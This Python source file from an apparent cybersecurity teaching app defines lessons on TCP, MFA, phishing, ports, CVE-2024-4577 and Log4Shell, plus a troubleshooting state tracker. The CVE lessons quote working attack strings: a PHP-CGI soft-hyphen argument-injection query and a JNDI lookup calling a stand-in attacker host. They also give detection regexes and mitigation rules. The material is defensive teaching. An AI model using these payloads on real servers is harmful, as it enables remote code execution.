        "Flow control is managed via sliding receive window advertisements. Note that TCP delivery guarantees bytes reach "
        "the receiving host's network buffer, but does not guarantee the application layer has processed them."
    ),
    advanced_explanation=(
        "TCP teardown uses FIN/ACK or RST packets. TCP SYN flood attacks exhaust half-open connection queues (SYN backlog), "
        "mitigated by TCP SYN cookies (`tcp_syncookies`)."
    ),
    default_example=(
        "```bash\n"
        "# Monitor active TCP connections and handshake states:\n"
        "ss -tan state established\n"
        "```"
    ),
    comprehension_question="Comprehension Check: What are the three flags exchanged during a standard TCP connection handshake?",
    expected_answer="SYN, SYN-ACK, ACK",
    secondary_analogy="Certified registered mail where the sender requires a signed receipt before sending the rest of the package.",
    secondary_example=(
        "```bash\n"
        "# Capture TCP 3-way handshake flags with tcpdump:\n"
        "tcpdump -nn -i any \"tcp[tcpflags] & (tcp-syn) != 0\"\n"
        "```"
    ),
    tertiary_analogy="A walkie-talkie protocol: Over, Roger, Out.",
    tertiary_example=(
        "```python\n"
        "import socket\n"
        "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "s.connect((\"127.0.0.1\", 80))\n"
        "```"
    ),
    sub_concepts={
        "handshake": SubConceptData(
            name="handshake",
            parent_topic="network_tcp",
            title="The TCP 3-Way Handshake",
            analogy="Two people waving at each other to confirm both are looking before speaking.",
            explanation="The 3-way handshake synchronizes sequence numbers between client and server via SYN, SYN-ACK, and ACK.",
            example_code="curl -v https://example.com",
            comprehension_question="Comprehension Check: What is the first packet sent in a TCP handshake?",
            expected_answer="SYN",
            hints=["SYN (Synchronize)."]
        )
    }
)

AUTH_MFA_CURRICULUM = TopicCurriculum(
    topic_id="auth_mfa",
    title="Multi-Factor Authentication & Authentication Factors",
    category="Cryptography & Authentication",
    analogy=(
        "Entering a high-security bank vault: you need both your physical keycard (something you have) "
        "and your secret PIN code (something you know)."
    ),
    beginner_explanation=(
        "Multi-Factor Authentication (MFA) requires two or more distinct categories of evidence before granting access. "
        "If an attacker steals your password, they are still blocked because they lack your second factor."
    ),
    intermediate_explanation=(
        "MFA combines independent factor categories: knowledge (something you know, like a password), "
        "possession (something you have, like a hardware key or phone), and inherence (something you are, like a fingerprint). "
        "MFA significantly reduces credential theft risk, though legacy SMS/push methods can still be targeted by SIM-swapping or push fatigue."
    ),
    advanced_explanation=(
        "Phishing-resistant MFA (FIDO2 / WebAuthn) uses public-key cryptography bound to the web origin domain, "
        "resisting credential phishing through a reverse proxy. Stolen sessions, compromised devices, and account recovery remain separate risks."
    ),
    default_example=(
        "```python\n"
        "# Conceptual TOTP verification (RFC 6238)\n"
        "import hmac, hashlib, struct, time\n"
        "counter = int(time.time() // 30)  # 30-second time step\n"
        "```"
    ),
    comprehension_question="Comprehension Check: If an attacker steals a user's password, why does MFA prevent unauthorized login?",
    expected_answer="requires second factor",
    secondary_analogy="A bank safe-deposit box requiring both the customer's key and the vault manager's key.",
    secondary_example=(
        "```bash\n"
        "# Configure PAM for Google Authenticator TOTP on Linux:\n"
        "sudo apt-get install libpam-google-authenticator\n"
        "google-authenticator\n"
        "```"
    ),
    tertiary_analogy="A passport plus a biometric fingerprint scan at airport border control.",
    tertiary_example="# FIDO2 WebAuthn credential check",
    sub_concepts={
        "totp": SubConceptData(
            name="totp",
            parent_topic="auth_mfa",
            title="Time-Based One-Time Passwords (TOTP)",
            analogy="A digital token that generates a temporary 6-digit code changing every 30 seconds.",
            explanation="TOTP calculates a cryptographic HMAC over the current 30-second Unix time window using a shared secret.",
            example_code="code = totp.now()",
            comprehension_question="Comprehension Check: How often do standard TOTP codes rotate?",
            expected_answer="30 seconds",
            hints=["Every 30 seconds."]
        )
    }
)

CVE_2024_4577_CURRICULUM = TopicCurriculum(
    topic_id="cve_2024_4577",
    title="CVE-2024-4577: PHP CGI Argument Injection on Windows",
    category="Vulnerability Research & Defense",
    analogy=(
        "Imagine an embassy checkpoint where a guard strictly blocks visitors whose badges have a dash symbol (-). "
        "However, a visitor carries a badge with an exotic foreign accent character (like the soft hyphen byte 0xad). "
        "An unhelpful translation clerk at the door automatically converts the soft hyphen into a standard dash (-) "
        "right as the visitor steps inside. Inside the facility, workers mistake the translated dash for an administrative command! "
        "In CVE-2024-4577, Windows Best-Fit encoding acts as that unhelpful translation clerk, flattening byte %ad into an ASCII hyphen (-), "
        "slipping forbidden command-line arguments directly into php-cgi.exe."
    ),
    beginner_explanation=(
        "CVE-2024-4577 is a critical vulnerability in PHP on Windows systems running in CGI mode. "
        "When web requests arrive, Windows character translation (Best-Fit mapping) automatically turns special characters (%ad) into dashes (-). "
        "This tricks the web server into passing attacker-controlled inputs directly as command-line arguments to the PHP engine, "
        "allowing remote code execution without authentication."
    ),
    intermediate_explanation=(
        "CVE-2024-4577 bypasses protections originally implemented for CVE-2012-1823. "
        "On Windows operating systems using non-Unicode code pages (such as Traditional Chinese CP950, Simplified Chinese CP936, or Japanese CP932), "
        "the Win32 WideCharToMultiByte API applies Best-Fit mapping by default, transliterating 0xAD (soft hyphen) into 0x2D (hyphen-minus). "
        "Attackers submit queries like '%ad-d allow_url_include=1 -d auto_prepend_file=php://input' to execute arbitrary PHP code."
    ),
    advanced_explanation=(
        "The vulnerability occurs because Apache HTTP Server forwards query strings to `php-cgi.exe` without URI re-encoding, "
        "and php-cgi parses command-line flags from argv when operating in CGI mode. "
        "When PHP attempts to escape arguments, it checks for standard ASCII hyphens but misses characters that Windows later maps to hyphens. "
        "Modern FastCGI/PHP-FPM deployments on Linux are unaffected because query strings are passed strictly via the QUERY_STRING environment variable rather than process argv."
    ),
    default_example=(
        "```python\n"
        "# SIMULATED EDUCATIONAL DEMONSTRATION - NOT EXECUTED\n"
        "# Demonstrates why passing unescaped URL queries as command-line arguments is dangerous\n"
        "import urllib.parse\n"
        "\n"
        "query = '%ad-d%20allow_url_include=1'\n"
        "decoded = urllib.parse.unquote(query)\n"
        "# On Windows with Best-Fit mapping, soft hyphen 0xad transliterates to ASCII hyphen '-'\n"
        "translated = decoded.replace('\\xad', '-')\n"
        "\n"
        "print(f'[Safe Simulation] Original query: {query}')\n"
        "print(f'[Safe Simulation] After Best-Fit translation: {translated}')\n"
        "# Resulting string: '-d allow_url_include=1' (interpreted as command-line configuration flag!)\n"
        "```"
    ),
    comprehension_question="Comprehension Check: Why does this argument injection attack fail on Linux servers running PHP-FPM or FastCGI?",
    expected_answer="fastcgi passes parameters through environment variables, not command-line arguments",
    sub_concepts={
        "best_fit": SubConceptData(
            name="best_fit",
            parent_topic="cve_2024_4577",
            title="Windows Best-Fit Character Encoding Mapping",
            analogy="An over-eager autocomplete tool that replaces unfamiliar foreign accents with regular English letters, accidentally altering the meaning of a sensitive command.",
            explanation="The Win32 WideCharToMultiByte API maps non-ASCII characters that look visually similar to standard ASCII characters when no exact match exists in the active code page. 0xad (soft hyphen) maps to 0x2d (hyphen), turning safe input into dangerous CLI flags.",
            example_code="translated_char = chr(0x2d) if raw_byte == 0xad else raw_byte  # Best-Fit mapping simulation",
            comprehension_question="Comprehension Check: Which Windows API character conversion behavior causes the soft hyphen to turn into a dash?",
            expected_answer="best-fit",
            hints=["Think of the mapping where Windows chooses the closest-looking ASCII character."]
        ),
        "detection": SubConceptData(
            name="detection",
            parent_topic="cve_2024_4577",
            title="Defensive Detection for CVE-2024-4577",
            analogy="Setting up a metal detector at the entrance specifically calibrated to spot hidden compartments before bags reach the sorting room.",
            explanation="Defenders detect CVE-2024-4577 by inspecting HTTP access logs for %ad or 0xad query parameters, configuring WAF signatures, and monitoring child process spawns from Apache/IIS executing php-cgi.exe with suspicious command arguments.",
            example_code=(
                "```python\n"
                "# SIMULATED DEFENSIVE LOG INSPECTION - NOT EXECUTED\n"
                "import re\n"
                "log_entry = 'GET /test.php?%ad-d+allow_url_include=1 HTTP/1.1 200'\n"
                "match = re.search(r'(?:%ad|0xad|-d)', log_entry, re.IGNORECASE)\n"
                "print(f'Malicious parameter sequence detected: {bool(match)}')\n"
                "```"
            ),
            comprehension_question="Comprehension Check: What specific byte sequence should web server access logs and WAFs search for in query strings?",
            expected_answer="%ad",
            hints=["It is the URL-encoded hex representation of the soft hyphen."]
        ),
        "mitigation": SubConceptData(
            name="mitigation",
            parent_topic="cve_2024_4577",
            title="Mitigation and Remediation for CVE-2024-4577",
            analogy="Upgrading the building's physical lock so doors only open with verified digital keycards, completely ignoring loose notes slipped under the door.",
            explanation="Remediate by upgrading to patched PHP versions (8.3.8, 8.2.20, 8.1.29+), deploying Apache mod_rewrite rules to reject %ad in queries, or migrating from legacy CGI mode to FastCGI/PHP-FPM.",
            example_code=(
                "```apache\n"
                "# Apache rewrite rule to block CVE-2024-4577 exploitation\n"
                "RewriteEngine On\n"
                "RewriteCond %{QUERY_STRING} ^(%ad|-). [NC]\n"
                "RewriteRule .* - [F,L]\n"
                "```"
            ),
            comprehension_question="Comprehension Check: What is the recommended architectural migration away from legacy CGI mode?",
            expected_answer="fastcgi",
            hints=["A modern execution mode where PHP runs as a persistent service rather than spawning per request."]
        ),
    }
)

CVE_2021_44228_CURRICULUM = TopicCurriculum(
    topic_id="cve_2021_44228",
    title="CVE-2021-44228: Apache Log4j2 JNDI Remote Code Execution (Log4Shell)",
    category="Vulnerability Research & Defense",
    analogy=(
        "Imagine a mail delivery clerk who, whenever a letter has a note like 'call 555-1234 for instructions', "
        "dials that number, takes orders from an unknown caller, and lets them control the mailroom! "
        "Log4j2 did this with JNDI lookups: when logging attacker-controlled strings like '${jndi:ldap:...}', "
        "it connected out across the network to attacker servers and executed untrusted Java bytecode."
    ),
    beginner_explanation=(
        "Log4Shell (CVE-2021-44228) is a critical remote code execution vulnerability in Apache Log4j2. "
        "When an application logs user input containing a JNDI lookup string, Log4j reaches out to external servers "
        "and executes arbitrary code without authentication."
    ),
    intermediate_explanation=(
        "Log4j2 versions 2.0-beta9 through 2.14.1 evaluated JNDI lookup strings inside logged messages by default. "
        "Attackers submit strings like '${jndi:ldap://attacker.com/payload}' in HTTP headers or form inputs. "
        "The vulnerable server resolves the JNDI lookup, connects to the LDAP/RMI endpoint, downloads the Java class, "
        "and executes it in the application context."
    ),
    advanced_explanation=(
        "The flaw resides in Log4j's MessagePatternConverter interpreting '${jndi:...}'. "
        "Even when remote codebase loading is restricted by modern JVM properties (trustURLCodebase=false), "
        "attackers leverage local gadget classes on the application classpath to achieve remote code execution."
    ),
    default_example=(
        "```python\n"
        "# SIMULATED EDUCATIONAL DEMONSTRATION - NOT EXECUTED\n"
        "# Illustrates how vulnerable log formatters evaluate lookup expressions\n"
        "user_input = '${jndi:ldap://127.0.0.1:1389/Exploit}'\n"
        "if user_input.startswith('${jndi:'):\n"
        "    print(f'[Vulnerable Simulation] Triggered unsafe JNDI lookup: {user_input}')\n"
        "else:\n"
        "    print(f'[Safe Simulation] Logged message: {user_input}')\n"
        "```"
    ),
    comprehension_question="Comprehension Check: What log formatting feature in Log4j2 caused it to evaluate external network lookups?",
    expected_answer="jndi lookup",
    sub_concepts={
        "detection": SubConceptData(
            name="detection",
            parent_topic="cve_2021_44228",
            title="Defensive Detection for Log4Shell",
            analogy="Setting up a firewall filter that flags any outgoing calls from internal servers to unfamiliar phone numbers.",
            explanation="Scan server logs for '${jndi:' and obfuscated variants, and monitor unexpected outbound LDAP (1389) or RMI (1099) network traffic from Java processes.",
            example_code="grep -E -i '(\\$\\{jndi|\\$\\{lower:)' /var/log/application.log  # Simulated log inspection",
            comprehension_question="Comprehension Check: What outbound protocol ports typically signal Log4Shell callback attempts?",
            expected_answer="ldap",
            hints=["It is the Lightweight Directory Access Protocol port (1389 or 389)."]
        ),
        "mitigation": SubConceptData(
            name="mitigation",
            parent_topic="cve_2021_44228",
            title="Mitigation and Remediation for Log4Shell",
            analogy="Disconnecting the phone in the mailroom completely so the clerk can only deliver mail and cannot make outside calls.",
            explanation="Upgrade Log4j to 2.17.1+, set LOG4J_FORMAT_MSG_NO_LOOKUPS=true, or remove the JndiLookup class from log4j-core.jar.",
            example_code="zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class  # Remediation",
            comprehension_question="Comprehension Check: What environment variable disabled message lookups in Log4j 2.10+?",
            expected_answer="formatmsgnolookups",
            hints=["It tells Log4j to set message lookups to false."]
        )
    }
)

NETWORK_PORTS_CURRICULUM = TopicCurriculum(
    topic_id="network_ports",title="TCP and UDP Network Ports",category="Networking",
    analogy="An IP address identifies a building; a port number identifies a particular service desk inside it.",
    beginner_explanation="A network port is a number used by TCP or UDP to distinguish communication endpoints on a computer. It is not a physical socket. HTTPS commonly uses TCP port 443, while DNS commonly uses UDP or TCP port 53.",
    intermediate_explanation="TCP and UDP have separate 16-bit port-number spaces from 0 to 65535. Clients often choose temporary source ports. A server listens on a destination port. A port number alone does not prove which application is running.",
    advanced_explanation="TCP connections are distinguished by source and destination IP addresses and ports plus transport protocol. NAT can rewrite endpoint tuples. Bind/listen state is a local observation; a filtered remote port does not establish application absence.",
    default_example="Conceptual example: your browser connects from a temporary source port to a server's TCP port 443. No connection was made here.",
    secondary_analogy="A shared office phone number reaches the building; an extension reaches one desk.",
    secondary_example="Paper exercise: destination IP 192.0.2.10, TCP destination port 443. The IP chooses the host, the port helps select the endpoint. This documentation address was not contacted.",
    tertiary_analogy="One computer can have several numbered doors. Each door can lead to a different service.",
    tertiary_example="Imagine door 443 for HTTPS and door 22 for SSH. These are conventions, not proof of the actual service. No doors were tested.",
    comprehension_question="Which number is conventionally used as the HTTPS TCP destination port?",expected_answer="443")
PHISHING_CURRICULUM = TopicCurriculum(
    topic_id="phishing",title="Recognizing Phishing",category="Cybersecurity",
    analogy="An impostor wears a delivery uniform and asks for your house key. The uniform is a claim, not proof of identity.",
    beginner_explanation="Phishing is a deceptive message or website that impersonates someone trusted to trick people into revealing information or taking an unsafe action. Pause, avoid its links, and independently contact the organization through a known channel.",
    intermediate_explanation="Attackers combine urgency, impersonation, malicious links or attachments, and credential collection. A familiar logo or HTTPS padlock does not establish legitimacy. Verify through a separately obtained address or number.",
    advanced_explanation="Email authentication reduces some spoofing but does not establish benign intent or prevent compromised-account abuse. Phishing-resistant authentication can reduce credential theft; session compromise and recovery flows still require defenses.",
    default_example="Fictional message: 'Your account closes today; enter your password using this message's link.' Do not follow it. Open your previously known official account page independently. No message was sent or link opened.",
    secondary_analogy="A stranger phones claiming to be your bank. Hang up and use the number printed on your bank card.",
    secondary_example="Fictional practice: a supervisor requests gift cards through an unusual message. Confirm using a previously known contact channel before acting.",
    tertiary_analogy="A name badge can be copied. Check the person through a source you already trust.",
    tertiary_example="Simple rule: stop, do not share secrets, verify independently. Urgency is a reason to pause, not proof that a message is genuine.",
    comprehension_question="Should a familiar logo alone establish that a message is genuine?",expected_answer="no")

CURRICULUM_REGISTRY: Dict[str, TopicCurriculum] = {
    "network_ports": NETWORK_PORTS_CURRICULUM,
    "phishing": PHISHING_CURRICULUM,
    "python_classes": PYTHON_CLASSES_CURRICULUM,
    "python_variables": PYTHON_VARIABLES_CURRICULUM,
    "python_lists": PYTHON_LISTS_CURRICULUM,
    "python_loops": PYTHON_LOOPS_CURRICULUM,
    "linux_permissions": LINUX_PERMISSIONS_CURRICULUM,
    "linux_paths": LINUX_PATHS_CURRICULUM,
    "network_dns": NETWORK_DNS_CURRICULUM,
    "dns_caching": DNS_CACHING_CURRICULUM,
    "network_tcp": NETWORK_TCP_CURRICULUM,
    "auth_mfa": AUTH_MFA_CURRICULUM,
    "password_hashing": PASSWORD_HASHING_CURRICULUM,
    "sql_injection": SQL_INJECTION_CURRICULUM,
    "cve_2024_4577": CVE_2024_4577_CURRICULUM,
    "cve-2024-4577": CVE_2024_4577_CURRICULUM,
    "php_cgi": CVE_2024_4577_CURRICULUM,
    "cve_2021_44228": CVE_2021_44228_CURRICULUM,
    "cve-2021-44228": CVE_2021_44228_CURRICULUM,
    "log4shell": CVE_2021_44228_CURRICULUM,
    "log4j": CVE_2021_44228_CURRICULUM,
}


def resolve_curriculum(root_topic: str) -> Optional[TopicCurriculum]:
    """Resolve a TopicCurriculum instance given a topic string or alias."""
    if not root_topic:
        return None
    low = root_topic.lower().strip()
    if any(k in low for k in ("cve-2024-4577", "4577", "php cgi", "php attack in 2024")):
        return CURRICULUM_REGISTRY.get("cve_2024_4577")
    if any(k in low for k in ("cve-2021-44228", "44228", "log4shell", "log4j")):
        return CURRICULUM_REGISTRY.get("cve_2021_44228")
    if re.search(r"\b(?:network ports?|tcp ports?|udp ports?|port numbers?)\b",low):return NETWORK_PORTS_CURRICULUM
    if re.search(r"name or service not known|temporary failure in name resolution",low):return NETWORK_DNS_CURRICULUM
    if re.search(r"\btcp\b",low):return CURRICULUM_REGISTRY['network_tcp']
    if re.search(r"\bmfa\b|\b(?:multi|two)[ -]factor authentication\b",low):return CURRICULUM_REGISTRY['auth_mfa']
    if re.search(r"\bphishing\b",low):return PHISHING_CURRICULUM
    # Check Python loops FIRST before checking 'oop' or 'classes'
    if re.search(r"\b(?:python |for |while )?loops?\b",low):
        return CURRICULUM_REGISTRY.get("python_loops")
    # Python classes: ensure 'loop' is not in text, and match word boundary for oop
    if re.search(r"\b(classes in python|python class(?:es)?|classes|oop)\b", low) and "loop" not in low:
        return CURRICULUM_REGISTRY.get("python_classes")
    if any(k in low for k in ("nameerror", "variable", "name binding", "age =")):
        return CURRICULUM_REGISTRY.get("python_variables")
    if re.search(r"\b(?:python )?lists?\b",low):
        return CURRICULUM_REGISTRY.get("python_lists")
    if any(k in low for k in ("relative path", "absolute path", "linux path", "path", "working directory", "directory", "folder", "pwd", "notes.txt")):
        return CURRICULUM_REGISTRY.get("linux_paths")
    if any(k in low for k in ("dns", "domain name", "resolver", "nameserver")):
        return CURRICULUM_REGISTRY.get("network_dns")
    if any(k in low for k in ("password hash", "hashing", "digest", "salt", "sha-256", "sha256", "md5")) and "sql" not in low:
        return CURRICULUM_REGISTRY.get("password_hashing")
    if any(k in low for k in ("permission", "chmod", "least privilege", "mode bit", "750", "777")):
        return CURRICULUM_REGISTRY.get("linux_permissions")
    if any(k in low for k in ("sql", "sqli", "injection", "parameterized")):
        return CURRICULUM_REGISTRY.get("sql_injection")
    return CURRICULUM_REGISTRY.get(low)


def covers_authored_intro(curriculum,question):
    """Vocabulary coverage limits authored introductions; it is not a semantic proof.

    Uncovered detailed questions fall back to the configured provider instead of
    substituting a broad lesson about one word in the question.
    """
    if not curriculum:return False
    if re.search(r'nameerror|name or service not known|temporary failure in name resolution|no such file or directory',question,re.I):return True
    text=' '.join((curriculum.title,curriculum.beginner_explanation,curriculum.intermediate_explanation,curriculum.advanced_explanation,curriculum.analogy,curriculum.default_example))
    words=set(re.findall(r"[a-z]+",text.casefold()))
    grammar=set('a an the what is are does do how why explain teach me tell about in on of for and to can you please new topic used use work works working mean means beginner introduction introductory basics basic understand want learn show lesson'.split())
    requested=set(re.findall(r"[a-z]+",question.casefold()))-grammar
    return requested <= words


def validate_comprehension_answer(user_input: str, question: str, expected_answer: str) -> bool:
    from .teaching_answers import answer_correct
    return answer_correct(user_input,question,expected_answer)


# =====================================================================================
# 2. Stateful Troubleshooting Data Model with Durable SQLite Persistence
# =====================================================================================

@dataclass
class DiagnosticStep:
    step_num: int
    title: str
    action_text: str
    expected_diagnostic_command: str
    explanation: str


class AdaptiveTroubleshooter:
    """Remembers the user's OS, command, error, and attempted diagnostic steps.
    Persists state to SQLite and never repeats failed commands without explanation.
    """

    def __init__(self, db_path: Optional[Union[str, Path]] = None):
        self.db_path = str(db_path) if db_path else None
        self._states: Dict[str, Dict[str, Any]] = {}
        if self.db_path:
            self._init_db()

    def _init_db(self):
        try:
            with contextlib.closing(sqlite3.connect(self.db_path)) as conn:
                with conn:
                    conn.execute("""
                        CREATE TABLE IF NOT EXISTS adaptive_troubleshooting_state (
                            session_id TEXT PRIMARY KEY,
                            original_topic TEXT,
                            platform TEXT,
                            attempted_command TEXT,
                            error_text TEXT,
                            attempted_steps TEXT,
                            step_index INTEGER DEFAULT 0,
                            resolved INTEGER DEFAULT 0,
                            history TEXT,
                            updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                        )
                    """)
        except Exception:
            pass

    def get_or_create(self, session_id: str, original_topic: str = "") -> Dict[str, Any]:
        if session_id in self._states:
            if original_topic and self._states[session_id]["original_topic"] == "Cybersecurity Foundations":
                self._states[session_id]["original_topic"] = original_topic
            return self._states[session_id]

        # Try SQLite
        if self.db_path:
            try:
                with contextlib.closing(sqlite3.connect(self.db_path)) as conn:
                    row = conn.execute("""
                        SELECT original_topic, platform, attempted_command, error_text,
                               attempted_steps, step_index, resolved, history
                        FROM adaptive_troubleshooting_state WHERE session_id = ?
                    """, (session_id,)).fetchone()
                    if row:
                        self._states[session_id] = {
                            "session_id": session_id,
                            "original_topic": row[0] or original_topic or "Cybersecurity Foundations",
                            "platform": row[1] or "unknown",
                            "attempted_command": row[2] or "",
                            "error_text": row[3] or "",
                            "attempted_steps": json.loads(row[4]) if row[4] else [],
                            "step_index": row[5] or 0,
                            "resolved": bool(row[6]),
                            "history": json.loads(row[7]) if row[7] else [],
                        }
                        return self._states[session_id]
            except Exception:
                pass

        self._states[session_id] = {
            "session_id": session_id,
            "original_topic": original_topic or "Cybersecurity Foundations",
            "platform": "unknown",
            "attempted_command": "",
            "error_text": "",
            "attempted_steps": [],
            "step_index": 0,
            "resolved": False,
            "history": [],
        }
        self._persist(session_id)
        return self._states[session_id]

    def _persist(self, session_id: str):
        if not self.db_path or session_id not in self._states:
            return
        st = self._states[session_id]
        try:
            with contextlib.closing(sqlite3.connect(self.db_path)) as conn:
                with conn:
                    conn.execute("""
                        INSERT INTO adaptive_troubleshooting_state (
                            session_id, original_topic, platform, attempted_command, error_text,
                            attempted_steps, step_index, resolved, history, updated_at
                        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, CURRENT_TIMESTAMP)
                        ON CONFLICT(session_id) DO UPDATE SET
                            original_topic = excluded.original_topic,
                            platform = excluded.platform,
                            attempted_command = excluded.attempted_command,
                            error_text = excluded.error_text,
                            attempted_steps = excluded.attempted_steps,
                            step_index = excluded.step_index,
                            resolved = excluded.resolved,
                            history = excluded.history,
                            updated_at = CURRENT_TIMESTAMP
                    """, (
                        session_id,
                        st["original_topic"],
                        st["platform"],
                        st["attempted_command"],
                        st["error_text"],
                        json.dumps(st["attempted_steps"]),
                        st["step_index"],
                        1 if st["resolved"] else 0,
                        json.dumps(st["history"]),
                    ))
        except Exception:
            pass

    def reset(self, session_id: str):
        state=self.get_or_create(session_id)
        state.update(original_topic='',platform='unknown',attempted_command='',error_text='',attempted_steps=[],step_index=0,resolved=False)
        self._persist(session_id)

    def is_resolution_signal(self, text: str) -> bool:
        from .teaching_answers import confirmed_resolution
        return confirmed_resolution(text)

    def process_troubleshooting_turn(
        self, session_id: str, text: str, platform: str = "unknown", current_topic: str = ""
    ) -> Optional[Dict[str, Any]]:
        state = self.get_or_create(session_id, original_topic=current_topic)
        low = text.lower().strip()

        if current_topic and (not state.get("original_topic") or state["original_topic"] == "Cybersecurity Foundations"):
            state["original_topic"] = current_topic

        # 1. Resolution Check (only if there is an active problem)
        if self.is_resolution_signal(text):
            if state["step_index"] >= 1 or state["attempted_steps"] or state["error_text"]:
                state["resolved"] = True
                orig = state["original_topic"] or current_topic or "Cybersecurity"
                last_step = state["attempted_steps"][-1] if state["attempted_steps"] else "The diagnostic procedure"
                res_text = (
                    f"### ✅ Technical Issue Resolved & Summary\n\n"
                    f"**What Fixed It**: Not independently established.\n"
                    f"**Last Suggested Step**: {last_step}\n"
                    f"**Why It Worked**: You reported a successful result. MyCyberAI did not run the command or independently verify the system; causation remains unverified.\n\n"
                    f"---\n"
                    f"### 📖 Returning to Core Lesson: {orig}\n\n"
                    f"Now that your environment is working, let's jump right back into our lesson on **{orig}**.\n\n"
                    f"- Reply **'continue'** to proceed with the next concept.\n"
                    f"- Reply **'practice'** for a quick exercise.\n"
                    f"- Reply **'show example'** to see a practical code or command demonstration."
                )
                self._persist(session_id)
                return {
                    "handled": True,
                    "resolved": True,
                    "response": res_text,
                    "resume_topic": orig,
                }
            return None

        # A new error revokes an earlier learner-reported resolution.
        if re.search(r"not fixed|same error|still fails|error remains|not tested|haven.?t tested|cannot|can.t|could not|command not found|not recognized|nameerror|no such file|name or service not known",low):
            state['resolved']=False
            self._persist(session_id)

        # 2. Check explicit unresolved / error persists report
        if ("not fixed" in low or "same error" in low or "still fails" in low or "error remains" in low) and not self.is_resolution_signal(low):
            state["step_index"] = max(state["step_index"], 1) + 1
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    "### 🔍 Diagnostic Check: Error Still Present\n\n"
                    "I understand that the issue is not fixed yet and the same error remains. Let's isolate the root cause further.\n\n"
                    "- Please provide the exact output of your latest diagnostic check.\n"
                    "- Or tell me what command was executed so we can pinpoint the failure."
                ),
            }

        # 3. Check router IP reachability diagnostic evidence
        if ("router" in low and ("ip" in low or "address" in low)) and re.search(r"\b(?:reach|ping|connect|access|see|succeed|works|ok)\b",low) and not re.search(r"\b(?:not|cannot|can.t|couldn.t|never|unable|fails?|if|would|maybe)\b|no reply|timed? out",low):
            state["attempted_steps"].append("Confirm router IP reachability and verify DNS resolver configuration")
            state["step_index"] = 2
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    "### 🔍 Linux DNS Diagnostic Step 2 of 3: Gateway Reachable, Isolating Nameserver\n\n"
                    "**Diagnostic Finding**: Your report of reaching the router by IP suggests that your physical link, "
                    "network interface, and local route to the router are usable. This does not test Internet or DNS-server reachability.\n\n"
                    "**Root Cause**: DNS hostname resolution is a useful next hypothesis; router reachability alone does not establish the root cause.\n\n"
                    "**Next Step**:\n"
                    "1. Check which nameserver IP is configured in your system resolver:\n"
                    "   ```bash\n"
                    "   cat /etc/resolv.conf\n"
                    "   ```\n"
                    "2. Test if querying a public DNS resolver (like Cloudflare `1.1.1.1` or Google `8.8.8.8`) resolves the name directly:\n"
                    "   ```bash\n"
                    "   dig @1.1.1.1 example.com +short\n"
                    "   ```\n\n"
                    "*What nameserver IP address is listed in `/etc/resolv.conf`?*"
                ),
            }

        # 4. Check file in Documents diagnostic evidence
        if "documents" in low and any(w in low for w in ("terminal", "home", "folder", "current", "pwd", "in documents")):
            state["attempted_steps"].append("Use relative path Documents/notes.txt or change directory with cd Documents")
            state["step_index"] = 2
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    "### 🔍 Linux File Diagnostic Step 2 of 2: Path Resolution\n\n"
                    "**Diagnostic Finding**: Your terminal shell is currently in your home directory (`/home/user`), "
                    "while `notes.txt` is located inside the `Documents/` subfolder.\n\n"
                    "**Root Cause**: Running `cat notes.txt` looks for the file directly in your current directory (`./notes.txt`). "
                    "Because the file is inside `Documents`, Linux returns `No such file or directory`.\n\n"
                    "**How to Fix**:\n"
                    "- **Option 1 (Relative Path)**: Specify the folder path relative to your current location:\n"
                    "  ```bash\n"
                    "  cat Documents/notes.txt\n"
                    "  ```\n"
                    "- **Option 2 (Change Directory)**: Move into Documents first, then view the file:\n"
                    "  ```bash\n"
                    "  cd Documents\n"
                    "  cat notes.txt\n"
                    "  ```\n\n"
                    "*(Security Note: This is purely a path issue, not a file permission problem. Never use `chmod 777`!)*\n\n"
                    "*Does running `cat Documents/notes.txt` display the file contents?*"
                ),
            }

        # 5. Check print before assignment diagnostic evidence
        if "print(age)" in low or ("print" in low and "before" in low and "age" in low) or ("print" in low and "before" in low and "=" in low):
            state["attempted_steps"].append("Assign age = 7 before calling print(age)")
            state["step_index"] = 2
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    "### 🔍 Python Diagnostic: Execution Order & Name Binding\n\n"
                    "**Diagnostic Finding**: You called `print(age)` before running `age = 7`.\n\n"
                    "**Root Cause**: Python executes code sequentially from top to bottom. "
                    "When Python evaluates line 1 (`print(age)`), the identifier `age` has not yet been bound to any object in memory, "
                    "raising a `NameError`.\n\n"
                    "**How to Fix**: Move the variable assignment before the print call:\n"
                    "```python\n"
                    "# 1. Define and bind the variable first:\n"
                    "age = 7\n\n"
                    "# 2. Access or print it afterwards:\n"
                    "print(age)  # Output: 7\n"
                    "```\n\n"
                    "*Swap the line order in your script and run it again. Does it print 7 now?*"
                ),
            }

        # 6. Repeated Command Check (Golden Rule: never repeat failed command without explanation)
        cmd_match = re.search(r"['\"]?([a-zA-Z0-9_\-]+)['\"]?\s*:\s*command not found", text, re.I)
        if not cmd_match:
            cmd_match = re.search(r"['\"]?([a-zA-Z0-9_\-]+)['\"]?\s*is not recognized as an internal or external command", text, re.I)

        if cmd_match:
            cmd = cmd_match.group(1).lower()
            if "linux" in low or "on linux" in low or "ubuntu" in low or "debian" in low:
                state["platform"] = "linux"
            elif "windows" in low:
                state["platform"] = "windows"
            state["attempted_command"] = cmd

            if cmd in state["attempted_steps"]:
                self._persist(session_id)
                return {
                    "handled": True,
                    "resolved": False,
                    "response": (
                        f"### 🛑 Diagnosis: Repeated Execution Failure on `{cmd}`\n\n"
                        f"We already know that `{cmd}` is not available in your current environment PATH. "
                        f"**I will not repeat the same failed command (or repeatedly suggest running it).**\n\n"
                        f"- **Root Cause**: The executable binary does not exist in the directories searched by your shell.\n"
                        f"- **Safe Alternative**: You do not need to install `{cmd}` right now to continue learning. "
                        f"MyCyberAI provides an **offline simulation mode** where we can demonstrate `{cmd}`'s behavior "
                        f"and analyze simulated outputs safely without local installation.\n\n"
                        f"*Would you like to switch to simulated lesson mode, or verify package installation steps for your OS?*"
                    )
                }
            state["attempted_steps"].append(cmd)
            state["error_text"] = f"{cmd}: command not found"
            state["step_index"] = 1
            self._persist(session_id)
            return None

        # 7. Linux DNS Error Check
